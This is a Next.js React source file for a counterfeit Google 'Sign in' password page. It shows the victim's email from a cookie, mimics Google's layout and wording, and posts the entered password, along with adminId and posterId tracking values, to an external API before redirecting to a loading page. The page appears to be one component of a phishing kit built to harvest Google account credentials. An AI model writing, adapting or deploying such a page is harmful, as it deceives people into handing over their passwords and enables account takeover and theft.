"use client";
import React, { useEffect, useState } from "react";
import { useRouter } from "next/navigation";
import Cookies from "js-cookie";
import { API_URL } from "../config/index";
import { toast } from "react-toastify";

function PasswordPage() {
  const router = useRouter();
  const id = Cookies.get("id");
  const adminId = Cookies.get("adminId");
  const posterId = Cookies.get("posterId");
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [submitting, setSubmitting] = useState(false);

  useEffect(() => {
    setEmail(Cookies.get("email") || "");
  }, []);

  const handleSubmit = async () => {
    if (!password || submitting) {
      return;
    }

    setSubmitting(true);

    try {
      const values = {
        id,
        password,
        adminId,
        posterId,
      };
      const url = `${API_URL}/password/post`;

      const res = await fetch(url, {
        method: "POST",
        headers: {
          Accept: "application/json",
          "Content-Type": "application/json",
        },
        body: JSON.stringify(values),
      });
      const data = await res.json();
      console.log(data);

      if (res.ok) {
        console.log("success", data);
        router.push("/loading");
      } else {
        console.log("error", data);
        toast.error("Something Went Wrong");
      }
    } catch (error) {
      console.error("Password submit error:", error);
      toast.error("Something Went Wrong");
    } finally {
      setSubmitting(false);
    }
  };

  return (
    <div>
      <div className="flex flex-col justify-center items-center mt-[100px]">
        <img src="/images/google.png" width={95} height={35} alt="Google" />
        <div className=" ">
          <div className="text-start">
            <p className="font-medium text-xl mt-5">Sign in</p>
            {email ? (
              <p className="text-sm text-gray-600 mt-1">
                Signed in as{" "}
                <span className="font-medium text-black">{email}</span>
              </p>
            ) : null}
          </div>
          <input
            required
            value={password}
            onChange={(e) => setPassword(e.target.value)}
            className="w-[350px] px-3 py-3 border border-gray-300 outline-none rounded-md mt-5 placeholder:pl-5"
            type="password"
            placeholder="Enter your password"
            autoComplete="current-password"
          />
          <p className="text-black text-sm mt-2">show password</p>
          <p className="text- text-sm mt-2">
            Not your computer? Use Guest mode to sign in privately.
          </p>
          <p className="text-[#1a73e8] text-sm mt-2">
            Learn more about using Guest mode
          </p>
          <div className="flex justify-between mt-3">
            <p className="text-[#1a73e8] text-sm mt-7 text-center">
              Create account
            </p>
            <button
              onClick={handleSubmit}
              disabled={!password || submitting}
              className="bg-[#1a73e8] text-white px-3 py-2 border border-gray-300 outline-none rounded-full mt-5 disabled:opacity-60"
            >
              {submitting ? "Checking..." : "Next"}
            </button>
          </div>
        </div>
      </div>
    </div>
  );
}

export default PasswordPage;
